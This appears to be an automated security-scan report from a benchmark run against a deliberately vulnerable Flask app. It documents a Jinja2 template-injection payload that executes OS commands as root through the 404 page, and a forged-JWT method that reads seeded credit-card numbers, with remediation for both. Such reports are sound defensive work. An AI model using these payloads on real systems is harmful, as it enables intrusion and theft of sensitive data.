# Dynamic security scan report

Probes are plain HTTP requests sent by secai itself inside an isolated, internet-less sandbox (not AI-authored code); findings below are judged from the REAL responses, with evidence.

- Confirmed findings: 2
- Unconfirmed leads (a hypothesis the model could not back with a real request or oracle; not a proven vulnerability): 0
- Entry points probed with no finding: 3
- Entry points not probed: 6
- Re-sent by the tool: 2 reproduced, 0 not reproduced (moved to unconfirmed leads), 0 not re-sendable (a request that writes is never sent twice)
- Quote specificity check: 2 specific, 0 non-discriminating (the quote also appears in responses the finding does not cite; moved to unconfirmed leads), 0 not compared (too few other responses)

## Findings
Proven: each cites a quote verified in a real response, or a deterministic oracle that confirmed it from requests code sent itself.
| ID | Severity | CWE | Entry point | Title | Scale | Confidence | PoE |
|---|---|---|---|---|---|---|---|
| D01 (reproduced) | critical | CWE-1336 | `404 error handler (any unknown path, reflected request.url)` | Jinja2 template injection in the 404 handler (request.url rendered with render_template_string) leads to unauthenticated remote command execution as root | - | 0.98 | 4 |
| D02 (reproduced) | high | CWE-347 | `GET /get/<cust_id>` | JWT signatures are not verified on /get/&lt;cust_id&gt; (insecure_verify) and the route has no ownership check, so any well-formed forged token reads every seeded customer's clear-text credit-card number | - | 0.95 | 3 |

### D01 - Jinja2 template injection in the 404 handler (request.url rendered with render_template_string) leads to unauthenticated remote command execution as root
`404 error handler (any unknown path, reflected request.url)` · critical · CWE-1336 · confidence 0.98 · PoE 4/4 · evidence: R13, R18, R21

**Reproduction:** 1) Send GET /x?p=%7B%7B7*7%7D%7D with no authentication. The 404 page body contains `<h3>http://target:5050/x?p=49</h3>` - the query string was evaluated by the template engine instead of being echoed. run_oracle kind=template_injection on /x param p confirmed: '{{402*434}}' returned 174468 while the invalid control '{{402x434}}' did not (request ids R14-R17).
2) Control showing ordinary reflection is not the mechanism: GET /x?p={{config}} (R18) returned the fully rendered Flask config object (`&lt;Config {&#39;JSON_AS_ASCII&#39;: ...`) in the same <h3>.
3) Escalate to command execution: GET /x?p={{url_for.__globals__['os'].popen('id').read()}} (R21) returned `<h3>http://target:5050/x?p=uid=0(root) gid=0(root) groups=0(root)</h3>` - the output of `id` executed on the host (running as root).
No authentication or token is required at any step; the payload only has to appear in the URL of a path that does not exist (or in any query string on such a path).

**Remediation:** Do not build the error template by interpolating request.url (or any user input) into render_template_string. Use a static template file, or pass the URL as a template variable: render_template('404.html', url=request.url) - Jinja autoescaping will then treat it as data. Apply the same rule to the /search error path (app.py:271-281) which has the identical pattern, and consider rendering the exception string the same way.

**Quoted evidence:** `uid=0(root) gid=0(root) groups=0(roo`

**Proof-of-exploitation rationale:** Arbitrary OS command execution was demonstrated: the payload's popen('id') output (uid=0 root) was returned in the HTTP response, giving full critical impact.

**Counterevidence considered:** Checked whether the reflection was merely HTML-escaped text or a redirect artefact: it is not - both `{{7*7}}` (R13, rendered as 49) and `{{config}}` (R18, full Config object) are evaluated, and the arithmetic differential against the invalid `{{402x434}}` control (oracle R14-R17) confirms a template engine, not string formatting. Also checked that the sink is reachable without credentials: no token, no cookie, no special header was sent in R13/R18/R21. The only limiting factor is that the input has to reach a URL that does not resolve to a route - trivially satisfiable by appending a query string to any 404 path, so it is not a real constraint.

### D02 - JWT signatures are not verified on /get/<cust_id> (insecure_verify) and the route has no ownership check, so any well-formed forged token reads every seeded customer's clear-text credit-card number
`GET /get/<cust_id>` · high · CWE-347 · confidence 0.95 · PoE 3/4 · evidence: R04, R05, R06, R07, R08, R20

**Reproduction:** 1) Mint a JWT with an obviously invalid signature, no login at all: base64url of {"alg":"HS256","typ":"JWT"} + base64url of {"user":"admin"} + signature `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa` (i.e. eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.aaaa...).
2) GET /get/1 with header `Authorization: <that forged token>` -> 200 with the full customer record of id 1, including `"cc_num": "6011759770900640"` (R04).
3) Repeat for ids 2,3,4,5: GET /get/2 (R05, cc_num 3088793192304391), /get/3 (R06, cc_num 3337073732822189), /get/4 (R07, cc_num 3112412767783729), /get/5 (R08, cc_num 4188137348925) - each returned a different customer's name, email, username and clear-text card number, with no ownership check on cust_id.
4) Control on the properly-verified sibling route: POST /fetch/customer with no Authorization header returns 403 {"Error": "Not Authenticated!"} (R20), showing the app does enforce a token check elsewhere - /get does not enforce a valid one.
Code (app/app.py:96-99) confirms the root cause: insecure_verify() calls jwt.decode(token, verify=False) and unconditionally returns True.

**Remediation:** Use real verification everywhere: jwt.decode(token, app.config['SECRET_KEY_HMAC'], algorithms=['HS256']) on /get as well, and delete insecure_verify(). Additionally tie the object to the caller - the token subject must be looked up and only that customer's record (or an explicit admin role) returned, never an arbitrary cust_id. Return credit-card numbers only in masked form.

**Quoted evidence:** `"cc_num": "6011759770900640"`

**Proof-of-exploitation rationale:** Actual sensitive data was extracted: clear-text credit-card numbers for all 5 customers were read back using a JWT with a deliberately invalid signature.

**Counterevidence considered:** Looked for anything limiting the exposure: the forged token's signature is a run of 'a' characters and still accepted, so it is not a weak-but-real signature check; the JWT header is explicitly HS256 and no alg confusion was needed. Checked that /get is not merely unauthenticated-but-harmless: each of the 5 ids returned a distinct customer with a full 16/13-digit cc_num. The one real constraint is scope - this is seeded, fabricated benchmark data (5 fixtures), so impact is bounded to the seeded records rather than a live card database; the mechanism (no signature verification, no ownership check) is what makes it high rather than medium.

## Static layer (source config / crypto / auth policy)
Facts of the target's own source or deployment config that no HTTP oracle can confirm from a response (secai/static_smells.py, deterministic - no model). Kept separate from the dynamically proven findings above; the black-box agent never reads this source.

| ID | CWE | File:line | Weakness |
|---|---|---|---|
| S01 | CWE-798 | `app/app.py:28` | Hard-coded framework secret key |
| S02 | CWE-307 | `app/app.py:135` | Login route with no brute-force throttling |
| S03 | CWE-327 | `app/app.py:141` | Password hashed with MD5 |
| S04 | CWE-307 | `app/app.py:151` | Login route with no brute-force throttling |
| S05 | CWE-307 | `app/app.py:171` | Login route with no brute-force throttling |

## Probed, no finding
`POST /fetch/customer (403 without Authorization token, R20)`, `POST /login (valid credentials handled correctly, R02/R03/R19/R22)`, `GET / 404 handler HTML-escaping of reflected URL for plain markup payloads (R09/R12/R18)`

## Not probed
- POST /search: SQL injection suspected from source (string-concatenated query) but no valid token was available in probe output to run it; no request sent
- POST /yaml_hammer: yaml.load sink read in source but no multipart file upload probe was sent
- POST /xxe_uploader and GET /xxe: routes present in source, no XML upload probe sent
- POST /register/user and POST /register/customer: unauthenticated creation / MD5 password / arbitrary ccn field read in source, no probe sent
- POST /login: brute-force / rate-limit behaviour not tested; only the seeded admin credential was used
- Route discovery: only the sitemap at / was fetched; no wordlist run, nested-path enumeration, parameter sweep or static JS/doc review was completed

## Coverage - what was checked and how it closed
The negative space behind "no finding": which risk was actually tested at each entry point, and why it didn't become a finding.

| Entry point | Risk area | Outcome | Evidence |
|---|---|---|---|
| `POST /fetch/customer` | missing authentication on a protected data route | ruled_out | Request without an Authorization header returned 403 {"Error": "Not Authenticated!"} - the route does enforce a token before returning anything, so no unauthenticated read exists on this path (unlike /get/&lt;id&gt;). |
| `GET / (index / sitemap)` | route_discovery - enumerating the full endpoint space | needs_follow_up | Only the sitemap page was fetched (R01 lists the app's own url_map). No wordlist run, no nested-path enumeration under discovered routes, no method matrix and no static JS/docs review were performed before the budget ran out, so the endpoint space cannot be claimed exhausted. |
| `POST /search` | SQL injection (query built by string concatenation, app.py:261) | needs_follow_up | Read in source: str_query = "SELECT first_name, last_name, username FROM customer WHERE username = '%s';" % search_term executed via db.engine.execute. No request was sent to /search because a real login token could not be surfaced in the response tool output, so this is untested, not cleared. |
| `POST /register/user, POST /register/customer` | unauthenticated account/customer creation and mass assignment | needs_follow_up | Source shows both routes create records with no authentication and MD5-hash passwords (app.py:134-167), and /register/customer accepts an arbitrary ccn field. No probe was sent, so nothing is confirmed or cleared. |
| `POST /yaml_hammer (and GET /yaml)` | insecure deserialisation via yaml.load on an uploaded file | needs_follow_up | Source shows yaml.load(y) on the uploaded file contents (app.py:329) with no SafeLoader; no multipart upload probe was sent, so the deserialisation sink was not exercised. |
| `POST /xxe_uploader, GET /xxe` | XXE on uploaded document parsing | needs_follow_up | Routes exist in source (app.py:284-308) but no XML probe was sent; unverified. |
| `POST /login` | JWT forgery / weak signing key and authentication brute force | no_issue_found | The login route itself behaved correctly in the probes: valid admin/admin123 credentials returned {"Authenticated": true} and no token for the response was retrievable in the tool output, so no weak-key cracking was attempted. The signature-verification weakness found is on /get (D02), not here. Brute-force rate limiting was not tested because only the seeded credential was used, so that aspect is unassessed rather than cleared. |
| `404 handler / reflected request.url` | reflected XSS / HTML injection in the error page | no_issue_found | The reflected URL is inserted into the template as data and HTML-escaped in the rendered output (e.g. `&lt;Config ...`, R18), so a plain markup payload is neutralised; the exploitable behaviour on this path is server-side template evaluation (finding D01), not client-side script reflection. |

## Exploration graph (agent mode only)
Built by code AFTER the scan, from records already verified elsewhere in this report (oracle calls, coverage rows, findings) - never from the model's own account of what it did. Idea from ARTEX's asset/exploration dual graph, see THIRD_PARTY_NOTICES.md.

```mermaid
flowchart LR
  subgraph EG["Exploration graph"]
    n0[fact: template_expression_evaluated: 402434 came back as 174]
    n1[/intent: missing authentication on a protected data route  PO/]
    n2[/intent: route_discovery - enumerating the full endpoint spac/]
    n3[/intent: SQL injection query built by string concatenation, a/]
    n4[/intent: unauthenticated account/customer creation and mass a/]
    n5[/intent: insecure deserialisation via yaml.load on an uploade/]
    n6[/intent: XXE on uploaded document parsing  POST /xxe_uploader/]
    n7[/intent: JWT forgery / weak signing key and authentication br/]
    n8[/intent: reflected XSS / HTML injection in the error page  40/]
    n9((finding: Jinja2 template injection in the 404 handler reques))
    n10((finding: JWT signatures are not verified on /get/cust_id ins))
  end
  subgraph AG["Asset graph"]
  end
  n1 --> n10
```

Full request log: `eval/results/2026-12-14/vfa_deepseek_n3/run3/dynamic_scan/requests.log` (one JSON line per request).
